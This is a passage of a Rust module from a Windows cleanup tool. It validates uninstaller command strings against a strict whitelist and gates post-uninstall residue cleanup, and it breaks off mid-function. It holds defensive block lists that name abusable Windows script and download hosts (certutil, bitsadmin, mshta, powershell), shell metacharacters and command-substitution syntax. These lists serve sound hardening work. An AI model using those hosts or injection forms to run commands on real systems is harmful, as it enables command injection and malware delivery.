//! Controlled official uninstaller launch validator, safe launcher, and `PathGuard` /
//! Restart Manager residue safety gate (`E6.2a`, Spec 10 §4.1–4.2).
//!
//! Security invariants:
//! - Default recommended uninstall path is ALWAYS the hardcoded URI `ms-settings:appsfeatures`
//!   (`UninstallLaunchMethod::MsSettings`), working uniformly for Win32 and Appx/MSIX apps.
//! - Optional local Win32 uninstaller launch (`UninstallLaunchMethod::ValidatedUninstaller`)
//!   NEVER invokes `cmd.exe /c` or any shell interpreter. It enforces a strict two-shape whitelist:
//!   1. `<SYSTEMROOT>\System32\msiexec.exe` with a single interactive `/X{GUID}` or `/I{GUID}`
//!      argument (no `/qn`, `/quiet`, `/passive`, properties, URLs, or extra args).
//!   2. An existing non-reparse local `.exe` strictly inside the app's own `install_location`,
//!      `%PROGRAMFILES%`, `%PROGRAMFILES(X86)%`, or `%LOCALAPPDATA%\Programs` (excluding OS
//!      subtrees, forbidden script/LOLBin hosts, UNC paths, silent switches, and shell metachars).
//! - Any Appx app, unconfirmed launch, or rejected `UninstallString` automatically downgrades to
//!   `ms-settings:appsfeatures` with a structured [`UninstallerRejection`].
//! - Post-uninstall residue cleanup is strictly `QuarantineOnly` (never `DirectDelete`), enforced
//!   through [`PathGuard`], anti-cheat blocking, whole-`C:\Windows` blocking, `%LOCALAPPDATA%\Packages`
//!   read-only downgrade, and [`LockInspector`] (explicitly surfacing `truncated`).

use std::fmt;
use std::fs;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use crate::error::ActionError;
use crate::guardrails::{
    canonicalize_action_path, is_metadata_reparse_point, matching_anti_cheat_segment, PathGuard,
    ProtectedCategory,
};
use crate::restart_manager::{LockCheckOptions, LockCheckReport, LockInspector};
use crate::uninstall_ledger::{UninstallInstallKind, UninstallLaunchMethod};

/// Hardcoded Windows Settings URI for Installed Apps (default recommended uninstall path).
pub const WINDOWS_APPS_FEATURES_URI: &str = "ms-settings:appsfeatures";
/// Maximum accepted raw `UninstallString` length (bytes).
pub const MAX_UNINSTALL_STRING_LEN: usize = 2048;
/// Maximum accepted argument count for a validated local Win32 `.exe` uninstaller.
pub const MAX_UNINSTALL_ARG_COUNT: usize = 16;
/// Maximum accepted length per argument for a validated local Win32 `.exe` uninstaller.
pub const MAX_UNINSTALL_ARG_LEN: usize = 260;

/// Executable basenames unconditionally rejected as Win32 local uninstaller hosts (Spec 10 §4.1).
pub const FORBIDDEN_UNINSTALL_HOST_EXES: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "rundll32.exe",
    "mshta.exe",
    "regsvr32.exe",
    "bitsadmin.exe",
    "certutil.exe",
    "conhost.exe",
    "explorer.exe",
    "forfiles.exe",
    "pcalua.exe",
    "bash.exe",
    "wsl.exe",
    "sh.exe",
    "python.exe",
    "pythonw.exe",
    "node.exe",
    "msiexec.exe",
];

/// Shell metacharacters and control characters unconditionally rejected in raw `UninstallString`.
pub const FORBIDDEN_SHELL_METACHARS: &[char] =
    &['&', '|', ';', '>', '<', '^', '`', '\r', '\n', '\0'];

/// Exact silent/unattended switches rejected to guarantee interactive user-supervised uninstall.
pub const FORBIDDEN_SILENT_SWITCHES: &[&str] = &[
    "/qn",
    "-qn",
    "/qb",
    "-qb",
    "/qr",
    "-qr",
    "/q",
    "-q",
    "/quiet",
    "-quiet",
    "--quiet",
    "/silent",
    "-silent",
    "--silent",
    "/verysilent",
    "-verysilent",
    "--verysilent",
    "/s",
    "-s",
    "/passive",
    "-passive",
    "--passive",
    "/unattended",
    "-unattended",
    "--unattended",
    "/norestart",
    "-norestart",
    "--norestart",
];

/// Installation classification checked before allowing an uninstall watch session (Spec 10 §4.1).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum UninstallEligibilityKind {
    Win32,
    Appx,
    System,
    RuleOnly,
}

/// Target software metadata evaluated for official uninstall eligibility & launch planning.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UninstallTargetEligibilityInput {
    pub software_id: String,
    pub display_name: String,
    pub install_kind: UninstallEligibilityKind,
    #[serde(default)]
    pub is_system_component: bool,
    #[serde(default)]
    pub is_inbox_store_app: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub install_location: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub uninstall_string: Option<String>,
}

/// Reason why a software target is barred from official uninstall tracking (Spec 10 §4.1).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum UninstallIneligibleReason {
    SystemComponent,
    InboxStoreApp,
    SystemInstallKind,
    RuleOnlySoftware,
}

impl fmt::Display for UninstallIneligibleReason {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::SystemComponent => {
                f.write_str("系统核心组件（is_system_component = true）禁止通过 DiskPulse 发起卸载")
            }
            Self::InboxStoreApp => {
                f.write_str("Windows 内置 Inbox Store 应用禁止通过 DiskPulse 发起卸载")
            }
            Self::SystemInstallKind => f.write_str("系统级安装项禁止通过 DiskPulse 发起卸载"),
            Self::RuleOnlySoftware => {
                f.write_str("仅由规则聚合识别的软件缺少官方安装记录，不支持发起官方卸载")
            }
        }
    }
}

/// Machine-readable reason why a Win32 `UninstallString` failed the strict whitelist.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum UninstallerRejectCode {
    NotWin32,
    ConfirmationRequired,
    EmptyOrTooLong,
    ControlCharOrMetachar,
    UncPathForbidden,
    EnvVarInjectionForbidden,
    ForbiddenHostExecutable,
    SilentSwitchForbidden,
    InvalidMsiExecSyntax,
    InvalidExecutablePath,
    OutsideAllowedAppRoots,
    BlacklistBlocked,
    ReparsePointForbidden,
    ExecutableNotFoundOnDisk,
    InvalidArguments,
}

/// Structured rejection detailing why a local Win32 uninstaller was denied and downgraded.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UninstallerRejection {
    pub code: UninstallerRejectCode,
    pub reason: String,
}

impl UninstallerRejection {
    fn new(code: UninstallerRejectCode, reason: impl Into<String>) -> Self {
        Self {
            code,
            reason: reason.into(),
        }
    }
}

impl fmt::Display for UninstallerRejection {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{:?}: {}", self.code, self.reason)
    }
}

/// Whitelisted local Win32 interactive uninstaller shape (Spec 10 §4.1).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum ValidatedUninstallerKind {
    /// `%SYSTEMROOT%\System32\msiexec.exe` with single interactive `/X{GUID}` or `/I{GUID}`.
    MsiExec {
        product_code_guid: String,
        mode_flag: String,
    },
    /// Local `.exe` strictly inside `install_location`, `Program Files*`, or `%LOCALAPPDATA%\Programs`.
    LocalAppUninstaller { matched_root: String },
}

/// Fully validated, shell-free local interactive Win32 uninstaller invocation.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ValidatedUninstaller {
    pub kind: ValidatedUninstallerKind,
    pub executable_path: PathBuf,
    pub args: Vec<String>,
    pub working_dir: PathBuf,
    /// Human-readable preview only; NEVER passed to a shell interpreter.
    pub preview_command: String,
}

/// Resolved safe launch plan for official uninstall (defaulting/downgrading to `ms-settings:appsfeatures`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UninstallLaunchPlan {
    pub install_kind: UninstallInstallKind,
    pub method: UninstallLaunchMethod,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub settings_uri: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub uninstaller: Option<ValidatedUninstaller>,
    pub downgraded_from_validated: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub downgrade_reason: Option<UninstallerRejection>,
}

/// Receipt returned after launching the official uninstall entry point.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UninstallLaunchReceipt {
    pub method: UninstallLaunchMethod,
    pub launched_target: String,
    pub downgraded_from_validated: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub downgrade_reason: Option<UninstallerRejection>,
}

/// Side-effect abstraction for launching Windows Apps Settings or a validated interactive Win32
/// uninstaller without invoking any command shell.
pub trait UninstallLauncher: Send + Sync {
    /// Launches the hardcoded `ms-settings:appsfeatures` Settings page.
    fn launch_ms_settings(&self) -> Result<(), ActionError>;

    /// Launches a pre-validated interactive Win32 uninstaller directly via `ShellExecuteW("open")`.
    fn launch_validated_uninstaller(
        &self,
        validated: &ValidatedUninstaller,
        guard: &PathGuard,
    ) -> Result<(), ActionError>;
}

/// Production Windows launcher using `ShellExecuteW("open")` (zero `cmd /c`, normal privilege).
#[derive(Debug, Default, Clone, Copy)]
pub struct WindowsUninstallLauncher;

impl UninstallLauncher for WindowsUninstallLauncher {
    fn launch_ms_settings(&self) -> Result<(), ActionError> {
        #[cfg(windows)]
        {
            use windows::core::{w, PCWSTR};
            use windows::Win32::UI::Shell::ShellExecuteW;
            use windows::Win32::UI::WindowsAndMessaging::SW_SHOWNORMAL;

            // SAFETY: Constant NUL-terminated UTF-16 literals; no user input passed.
            let result = unsafe {
                ShellExecuteW(
                    None,
                    w!("open"),
                    w!("ms-settings:appsfeatures"),
                    PCWSTR::null(),
                    PCWSTR::null(),
                    SW_SHOWNORMAL,
                )
            };
            let code = result.0 as isize;
            if code > 32 {
                Ok(())
            } else {
                Err(ActionError::CommandExecutionFailed {
                    template_id: "uninstall_ms_settings",
                    program: WINDOWS_APPS_FEATURES_URI.to_string(),
                    exit_code: Some(code as i32),
                    stderr: String::new(),
                    message: format!(
                        "ShellExecuteW failed to open {WINDOWS_APPS_FEATURES_URI} (code={code})"
                    ),
                })
            }
        }
        #[cfg(not(windows))]
        {
            Err(ActionError::CommandExecutionFailed {
                template_id: "uninstall_ms_settings",
                program: WINDOWS_APPS_FEATURES_URI.to_string(),
                exit_code: None,
                stderr: String::new(),
                message: "Windows Settings launch is only supported on Windows".to_string(),
            })
        }
    }

    fn launch_validated_uninstaller(
        &self,
        validated: &ValidatedUninstaller,
        guard: &PathGuard,
    ) -> Result<(), ActionError> {
        // TOCTOU defense: re-verify the binary on disk immediately before launching.
        verify_validated_uninstaller_on_disk(validated, guard).map_err(|rej| {
            ActionError::InvalidCommandParameter {
                template_id: "validated_uninstaller",
                parameter: "executable_path",
                reason: rej.to_string(),
            }
        })?;

        #[cfg(windows)]
        {
            use std::os::windows::ffi::OsStrExt;
            use windows::core::{w, PCWSTR};
            use windows::Win32::UI::Shell::ShellExecuteW;
            use windows::Win32::UI::WindowsAndMessaging::SW_SHOWNORMAL;

            let file_wide: Vec<u16> = validated
                .executable_path
                .as_os_str()
                .encode_wide()
                .chain(std::iter::once(0))
                .collect();
            let params_str = format_windows_shell_parameters(&validated.args);
            let params_wide: Option<Vec<u16>> = if params_str.is_empty() {
                None
            } else {
                Some(
                    params_str
                        .encode_utf16()
                        .chain(std::iter::once(0))
                        .collect(),
                )
            };
            let dir_wide: Vec<u16> = validated
                .working_dir
                .as_os_str()
                .encode_wide()
                .chain(std::iter::once(0))
                .collect();

            let params_ptr = params_wide
                .as_ref()
                .map(|v| PCWSTR(v.as_ptr()))
                .unwrap_or_else(PCWSTR::null);

            // SAFETY: All wide buffers are NUL-terminated and live across the Win32 call.
            let result = unsafe {
                ShellExecuteW(
                    None,
                    w!("open"),
                    PCWSTR(file_wide.as_ptr()),
                    params_ptr,
                    PCWSTR(dir_wide.as_ptr()),
                    SW_SHOWNORMAL,
                )
            };
            let code = result.0 as isize;
            if code > 32 {
                Ok(())
            } else {
                Err(ActionError::CommandExecutionFailed {
                    template_id: "validated_uninstaller",
                    program: validated.executable_path.display().to_string(),
                    exit_code: Some(code as i32),
                    stderr: String::new(),
                    message: format!(
                        "ShellExecuteW failed to launch validated uninstaller (code={code})"
                    ),
                })
            }
        }
        #[cfg(not(windows))]
        {
            let _ = (validated, guard);
            Err(ActionError::CommandExecutionFailed {
                template_id: "validated_uninstaller",
                program: validated.executable_path.display().to_string(),
                exit_code: None,
                stderr: String::new(),
                message: "Validated Win32 uninstaller launch is only supported on Windows"
                    .to_string(),
            })
        }
    }
}

/// Deterministic mock [`UninstallLauncher`] recording launch attempts for unit tests.
#[derive(Debug, Default)]
pub struct MockUninstallLauncher {
    launches: std::sync::Mutex<Vec<(UninstallLaunchMethod, String)>>,
    fail_with: Option<String>,
}

impl MockUninstallLauncher {
    pub fn succeeding() -> Self {
        Self::default()
    }

    pub fn failing(message: impl Into<String>) -> Self {
        Self {
            launches: std::sync::Mutex::new(Vec::new()),
            fail_with: Some(message.into()),
        }
    }

    pub fn recorded_launches(&self) -> Vec<(UninstallLaunchMethod, String)> {
        self.launches.lock().map(|g| g.clone()).unwrap_or_default()
    }
}

impl UninstallLauncher for MockUninstallLauncher {
    fn launch_ms_settings(&self) -> Result<(), ActionError> {
        if let Some(msg) = &self.fail_with {
            return Err(ActionError::CommandExecutionFailed {
                template_id: "uninstall_ms_settings",
                program: WINDOWS_APPS_FEATURES_URI.to_string(),
                exit_code: Some(1),
                stderr: String::new(),
                message: msg.clone(),
            });
        }
        if let Ok(mut g) = self.launches.lock() {
            g.push((
                UninstallLaunchMethod::MsSettings,
                WINDOWS_APPS_FEATURES_URI.to_string(),
            ));
        }
        Ok(())
    }

    fn launch_validated_uninstaller(
        &self,
        validated: &ValidatedUninstaller,
        _guard: &PathGuard,
    ) -> Result<(), ActionError> {
        if let Some(msg) = &self.fail_with {
            return Err(ActionError::CommandExecutionFailed {
                template_id: "validated_uninstaller",
                program: validated.executable_path.display().to_string(),
                exit_code: Some(1),
                stderr: String::new(),
                message: msg.clone(),
            });
        }
        if let Ok(mut g) = self.launches.lock() {
            g.push((
                UninstallLaunchMethod::ValidatedUninstaller,
                validated.preview_command.clone(),
            ));
        }
        Ok(())
    }
}

/// Allowed disposition for a verified uninstall residue path (Spec 10 §4.2–4.3).
///
/// Notice `DirectDelete` intentionally does NOT exist: uninstall residue cleanup is strictly
/// reversible dual-mode quarantine only.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum UninstallResidueDisposition {
    /// Passed `PathGuard`, anti-cheat, and symlink checks; permitted ONLY via dual-mode quarantine.
    QuarantineOnly,
    /// Protected `%LOCALAPPDATA%\Packages\*` container; read-only guidance only.
    ProtectedReadOnly,
    /// Hard-blocked by `PathGuard`, `C:\Windows`, anti-cheat, UNC, invalid path, or symlink escape.
    Blocked,
}

/// Final `PathGuard` + Restart Manager safety check report for a single uninstall residue path.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UninstallResidueGuardReport {
    pub input_path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub canonical_path: Option<String>,
    pub disposition: UninstallResidueDisposition,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub block_category: Option<ProtectedCategory>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub block_reason: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub lock_report: Option<LockCheckReport>,
    pub is_locked: bool,
    pub lock_check_truncated: bool,
}

/// Checks whether a software entry is eligible for official uninstall tracking (Spec 10 §4.1).
pub fn check_uninstall_target_eligibility(
    input: &UninstallTargetEligibilityInput,
) -> Result<UninstallInstallKind, UninstallIneligibleReason> {
    if input.is_system_component {
        return Err(UninstallIneligibleReason::SystemComponent);
    }
    if input.is_inbox_store_app {
        return Err(UninstallIneligibleReason::InboxStoreApp);
    }
    match input.install_kind {
        UninstallEligibilityKind::Win32 => Ok(UninstallInstallKind::Win32),
        UninstallEligibilityKind::Appx => Ok(UninstallInstallKind::Appx),
        UninstallEligibilityKind::System => Err(UninstallIneligibleReason::SystemInstallKind),
        UninstallEligibilityKind::RuleOnly => Err(UninstallIneligibleReason::RuleOnlySoftware),
    }
}

/// Validates a raw Win32 registry `UninstallString` against the strict two-shape whitelist
/// (Spec 10 §4.1):
/// 1. `%SYSTEMROOT%\System32\msiexec.exe` + single interactive `/X{GUID}` or `/I{GUID}`;
/// 2. Existing non-reparse local `.exe` inside `install_location`, `%PROGRAMFILES%`,
///    `%PROGRAMFILES(X86)%`, or `%LOCALAPPDATA%\Programs` with non-silent, metachar-free args.
pub fn validate_win32_uninstall_string(
    raw_uninstall_string: &str,
    install_location: Option<&str>,
    guard: &PathGuard,
    verify_on_disk: bool,
) -> Result<ValidatedUninstaller, UninstallerRejection> {
    let trimmed = raw_uninstall_string.trim();
    if trimmed.is_empty() || trimmed.len() > MAX_UNINSTALL_STRING_LEN {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::EmptyOrTooLong,
            "UninstallString 为空或超过安全长度上限（2048 字节）",
        ));
    }

    // Hard-reject any control char or shell chaining/redirection metacharacter upfront.
    if let Some(bad) = trimmed
        .chars()
        .find(|&c| c.is_control() || FORBIDDEN_SHELL_METACHARS.contains(&c))
    {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::ControlCharOrMetachar,
            format!("UninstallString 包含禁止的控制字符或 Shell 元字符 ({bad:?})"),
        ));
    }
    if trimmed.contains("$(") {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::ControlCharOrMetachar,
            "UninstallString 包含禁止的命令替换语法 '$('",
        ));
    }

    let (raw_exe, raw_rest) = split_executable_and_rest(trimmed)?;
    if raw_exe.starts_with(r"\\") || raw_exe.starts_with("//") {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::UncPathForbidden,
            "禁止从 UNC 网络共享路径启动卸载程序",
        ));
    }

    // Expand ONLY narrow trusted leading env prefixes mapped from `guard` (never `%COMSPEC%`!).
    let expanded_exe = expand_narrow_trusted_exe_prefix(&raw_exe, guard)?;
    if expanded_exe.contains('%') {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::EnvVarInjectionForbidden,
            "可执行路径包含未授权的环境变量占位符",
        ));
    }
    if raw_rest.contains('%') {
        return Err(UninstallerRejection::new(
            UninstallerRejectCode::EnvVarInjectionForbidden,
            "卸载参数包含未授权的环境变量占位符",
        ));
    }

    let args = split_safe_argv(&raw_rest)?;

    // Shape 1: `msiexec.exe` + strictly single `/X{GUID}` or `/I{GUID}` (interactive GUI only).
    if is_msiexec_reference(&expanded_exe, guard) {
        return validate_msiexec_invocation(&args, guard, verify_on_disk);
    }

    // Shape 2: Local application `.exe` strictly inside `install_location` / `Program Files*` /
    // `%LOCALAPPDATA%\Programs`.
    validate_local_app_uninstaller(
        &expanded_exe,
        &args,
        install_location,
        guard,
        verify_on_disk,
    )
}

/// Resolves the final safe official uninstall launch plan, automatically downgrading to
/// `ms-settings:appsfeatures` whenever `preferred_method == ValidatedUninstaller` is unconfirmed,
/// targets an Appx/MSIX app, or fails strict Win32 whitelist verification (Spec 10 §4.1).
pub fn resolve_uninstall_launch_plan(
    input: &UninstallTargetEligibilityInput,
    preferred_method: UninstallLaunchMethod,
    confirm_launch_official_uninstaller: bool,
    guard: &PathGuard,
    verify_on_disk: bool,
) -> Result<UninstallLaunchPlan, UninstallIneligibleReason> {
    let install_kind = check_uninstall_target_eligibility(input)?;

    if preferred_method == UninstallLaunchMethod::MsSettings {
        return Ok(UninstallLaunchPlan {
            install_kind,
            method: UninstallLaunchMethod::MsSettings,
            settings_uri: Some(WINDOWS_APPS_FEATURES_URI.to_string()),
            uninstaller: None,
            downgraded_from_validated: false,
            downgrade_reason: None,
        });
    }

    if !confirm_launch_official_uninstaller {
        return Ok(downgrade_to_ms_settings(
            install_kind,
            UninstallerRejection::new(
                UninstallerRejectCode::ConfirmationRequired,
                "未显式确认启动本地官方卸载器（confirm_launch_official_uninstaller = false），已自动降级至系统应用设置页",
            ),
        ));
    }

    if install_kind != UninstallInstallKind::Win32 {
        return Ok(downgrade_to_ms_settings(
            install_kind,
            UninstallerRejection::new(
                UninstallerRejectCode::NotWin32,
                "Appx/MSIX 应用不支持直接启动 Win32 本地卸载器，已自动降级至 ms-settings:appsfeatures",
            ),
        ));
    }

    let raw_uninst = match input.uninstall_string.as_deref() {
        Some(s) if !s.trim().is_empty() => s,
        _ => {
            return Ok(downgrade_to_ms_settings(
                install_kind,
                UninstallerRejection::new(
                    UninstallerRejectCode::EmptyOrTooLong,
                    "未找到该软件的 UninstallString，已自动降级至 ms-settings:appsfeatures",
                ),
            ));
        }
    };

    match validate_win32_uninstall_string(
        raw_uninst,
        input.install_location.as_deref(),
        guard,
        verify_on_disk,
    ) {
        Ok(validated) => Ok(UninstallLaunchPlan {
            install_kind,
            method: UninstallLaunchMethod::ValidatedUninstaller,
            settings_uri: None,
            uninstaller: Some(validated),
            downgraded_from_validated: false,
            downgrade_reason: None,
        }),
        Err(rejection) => Ok(downgrade_to_ms_settings(install_kind, rejection)),
    }
}

/// Executes a resolved [`UninstallLaunchPlan`] using the provided [`UninstallLauncher`].
pub fn execute_uninstall_launch(
    plan: &UninstallLaunchPlan,
    guard: &PathGuard,
    launcher: &dyn UninstallLauncher,
) -> Result<UninstallLaunchReceipt, ActionError> {
    match plan.method {
        UninstallLaunchMethod::MsSettings => {
            launcher.launch_ms_settings()?;
            Ok(UninstallLaunchReceipt {
                method: UninstallLaunchMethod::MsSettings,
                launched_target: WINDOWS_APPS_FEATURES_URI.to_string(),
                downgraded_from_validated: plan.downgraded_from_validated,
                downgrade_reason: plan.downgrade_reason.clone(),
            })
        }
        UninstallLaunchMethod::ValidatedUninstaller => {
            let Some(validated) = &plan.uninstaller else {
                return Err(ActionError::InvalidCommandParameter {
                    template_id: "validated_uninstaller",
                    parameter: "uninstaller",
                    reason: "missing ValidatedUninstaller payload for validated_uninstaller plan"
                        .to_string(),
                });
            };
            launcher.launch_validated_uninstaller(validated, guard)?;
            Ok(UninstallLaunchReceipt {
                method: UninstallLaunchMethod::ValidatedUninstaller,
                launched_target: validated.preview_command.clone(),
                downgraded_from_validated: false,
                downgrade_reason: None,
            })
        }
    }
}

/// Enforces the final `PathGuard` + anti-cheat + whole-`C:\Windows` + symlink + Restart Manager
/// gate for a single post-uninstall residue path (Spec 10 §4.2–4.3).
///
/// Guarantees:
/// - `C:\Windows` (entire subtree, including `C:\Windows\Temp`), `Windows.old`, `WindowsApps`,
///   cloud sync roots, WSL, anti-cheat directories, structural roots, UNC paths, and symlink
///   escapes are unconditionally [`UninstallResidueDisposition::Blocked`].
/// - `%LOCALAPPDATA%\Packages\*` is downgraded to [`UninstallResidueDisposition::ProtectedReadOnly`].
/// - Passing paths are strictly [`UninstallResidueDisposition::QuarantineOnly`] (never direct
///   delete) and include a [`LockCheckReport`] explicitly exposing `truncated`.
pub fn guard_uninstall_residue_path(
    path: &Path,
    guard: &PathGuard,
    lock_inspector: &dyn LockInspector,
    lock_options: &LockCheckOptions,
) -> UninstallResidueGuardReport {
    let input_path = path.to_string_lossy().into_owned();
    let canonical = match canonicalize_action_path(&input_path) {
        Ok(c) => c,
        Err(err) => {
            return UninstallResidueGuardReport {
                input_path,
                canonical_path: None,
                disposition: UninstallResidueDisposition::Blocked,
                block_category: None,
                block_reason: Some(err.to_string()),
                lock_report: None,
                is_locked: false,
                lock_check_truncated: false,
            };
        }
    };

    if canonical.starts_with(r"\\") {
        return blocked_residue_report(
            input_path,
            Some(canonical),
            None,
            "卸载残留清理仅允许本地盘符路径，禁止 UNC 网络共享路径".to_string(),
        );
    }

    // Spec 10 §4.2: block the ENTIRE `C:\Windows` subtree (do not inherit Delete's narrow Temp allowlist).
    if is_exact_or_under(&canonical, guard.windows_root()) {
        return blocked_residue_report(
            input_path,
            Some(canonical),
            Some(ProtectedCategory::WindowsRoot),
            "C:\\Windows 全子树禁止作为软件卸载残留清理".to_string(),
        );
    }

    // Anti-cheat hard block.
    if let Some(ac) = matching_anti_cheat_segment(&canonical) {
        return blocked_residue_report(
            input_path,
            Some(canonical),
            Some(ProtectedCategory::AntiCheat),
            format!("命中反作弊保护目录 '{ac}'，禁止作为卸载残留清理"),
        );
    }

    // Lexical PathGuard delete + junction checks.
    match guard.check_delete_violation(&input_path) {
        Ok(Some(violation)) => {
            if violation.category == ProtectedCategory::LocalAppDataPackages {
                return readonly_packages_report(input_path, canonical, violation.reason);
            }
            return blocked_residue_report(
                input_path,
                Some(canonical),
                Some(violation.category),
                violation.reason,
            );
        }
        Err(err) => {
            return blocked_residue_report(input_path, Some(canonical), None, err.to_string());
        }
        Ok(None) => {}
    }

    // On-disk reparse & symlink-escape check when path currently exists on disk.
    match fs::symlink_metadata(path) {
        Ok(meta) => {
            if is_metadata_reparse_point(&meta) {
                return blocked_residue_report(
                    input_path,
                    Some(canonical),
                    None,
                    "目标路径本身为重解析点或符号链接，禁止作为卸载残留清理".to_string(),
                );
            }
            if let Err(err) = guard.ensure_delete_allowed_on_disk(path) {
                let (category, reason) = match &err {
                    ActionError::BlacklistBlocked {
                        category, reason, ..
                    } => (Some(*category), reason.clone()),
                    _ => (None, err.to_string()),
                };
                if category == Some(ProtectedCategory::LocalAppDataPackages) {
                    return readonly_packages_report(input_path, canonical, reason);
                }
                return blocked_residue_report(input_path, Some(canonical), category, reason);
            }
            if let Ok(real_path) = fs::canonicalize(path) {
                let real_str = real_path.to_string_lossy();
                if let Ok(real_norm) = canonicalize_action_path(&real_str) {
                    if is_exact_or_under(&real_norm, guard.windows_root()) {
                        return blocked_residue_report(
                            input_path,
                            Some(canonical),
                            Some(ProtectedCategory::WindowsRoot),
                            "目标路径真实磁盘位置解析至 C:\\Windows 子树，已拦截".to_string(),
                        );
                    }
                    if let Some(ac) = matching_anti_cheat_segment(&real_norm) {
                        return blocked_residue_report(
                            input_path,
                            Some(canonical),
                            Some(ProtectedCategory::AntiCheat),
                            format!("目标路径真实磁盘位置命中反作弊目录 '{ac}'，已拦截"),
                        );
                    }
                }
            }

            // Run Restart Manager occupancy check (explicitly surfacing `truncated`).
            let lock_report = lock_inspector.inspect_path(path, lock_options).ok();
            let is_locked = lock_report.as_ref().is_some_and(LockCheckReport::is_locked);
            let lock_check_truncated = lock_report.as_ref().is_some_and(|r| r.truncated);

            UninstallResidueGuardReport {
                input_path,
                canonical_path: Some(canonical),
                disposition: UninstallResidueDisposition::QuarantineOnly,
                block_category: None,
                block_reason: None,
                lock_report,
                is_locked,
                lock_check_truncated,
            }
        }
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => UninstallResidueGuardReport {
            input_path,
            canonical_path: Some(canonical),
            disposition: UninstallResidueDisposition::QuarantineOnly,
            block_category: None,
            block_reason: None,
            lock_report: None,
            is_locked: false,
            lock_check_truncated: false,
        },
        Err(err) => blocked_residue_report(
            input_path,
            Some(canonical),
            None,
            format!("无法读取残留路径磁盘元数据：{err}"),
        ),
    }
}

/// Batch helper applying [`guard_uninstall_residue_path`] to a slice of paths in deterministic order.
pub fn guard_uninstall_residue_paths_batch<P: AsRef<Path>>(
    paths: &[P],
    guard: &PathGuard,
    lock_inspector: &dyn LockInspector,
    lock_options: &LockCheckOptions,
) -> Vec<UninstallResidueGuardReport> {
    paths
        .iter()
        .map(|p| guard_uninstall_residue_path(p.as_ref(), guard, lock_inspector, lock_options))
        .collect()
}

fn downgrade_to_ms_settings(
    install_kind: UninstallInstallKind,
    rejection: UninstallerRejection,
) -> UninstallLaunchPlan {
    UninstallLaunchPlan {
        install_kind,
        method: UninstallLaunchMethod::MsSettings,
        settings_uri: Some(WINDOWS_APPS_FEATURES_URI.to_string()),
        uninstaller: None,
        downgraded_from_validated: true,
        downgrade_reason: Some(rejection),
    }
}

fn blocked_residue_report(
    input_path: String,
    canonical_path: Option<String>,
    block_category: Option<ProtectedCategory>,
    reason: String,
) -> UninstallResidueGuardReport {
    UninstallResidueGuardReport {
        input_path,
        canonical_path,
        disposition: UninstallResidueDisposition::Blocked,
        block_category,
        block_reason: Some(reason),
        lock_report: None,
        is_locked: false,
        lock_check_truncated: false,
    }
}

fn readonly_packages_report(
    input_path: String,
    canonical_path: String,
    reason: String,
) -> UninstallResidueGuardReport {
    UninstallResidueGuardReport {
        input_path,
        canonical_path: Some(canonical_path),
        disposition: UninstallResidueDisposition::ProtectedReadOnly,
        block_category: Some(ProtectedCategory::LocalAppDataPackages),
        block_reason: Some(reason),
        lock_report: None,
        is_locked: false,
        lock_check_truncated: false,
    }
}

fn split_executable_and_rest(trimmed: &str) -> Result<(String, String), UninstallerRejection> {
    if let Some(after_quote) = trimmed.strip_prefix('"') {
        let Some(end_idx) = after_quote.find('"') else {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::InvalidExecutablePath,
                "UninstallString 起始引号未闭合",
            ));
        };
        let exe = after_quote[..end_idx].trim();
        if exe.is_empty() {
            return Err(UninstallerRejection::new(
                UninstallerRejectCode::InvalidExecutablePath,
                "UninstallString 可执行路径为空",
            ));
        }
        let rest = after_quote[end_idx + 1..].trim();
        return Ok((exe.to_string(), rest.to_string()));
    }

    // Handle bare `msiexec` / `msiexec.exe` without quotes.
    let lower = trimmed.to_ascii_lowercase();
    for prefix in ["msiexec.exe", "msiexec"] {
        if let Some(after) = lower.strip_prefix(prefix) {
            if after.is_empty() || after.starts_with(char::is_whitespace) {
                let exe = &trimmed[..prefix.len()];
                let rest = trimmed[prefix.len()..].trim();
                return Ok((exe.to_string(), rest.to_string()));
            }
        }
    }

    // Unquoted path: locate the first `.exe` followed by end-of-string or whitespace.
    let mut search_from = 0usize;
    while let Some(rel_pos) = lower[search_from..].find(".exe") {
        let exe_end = search_from + rel_pos + 4;
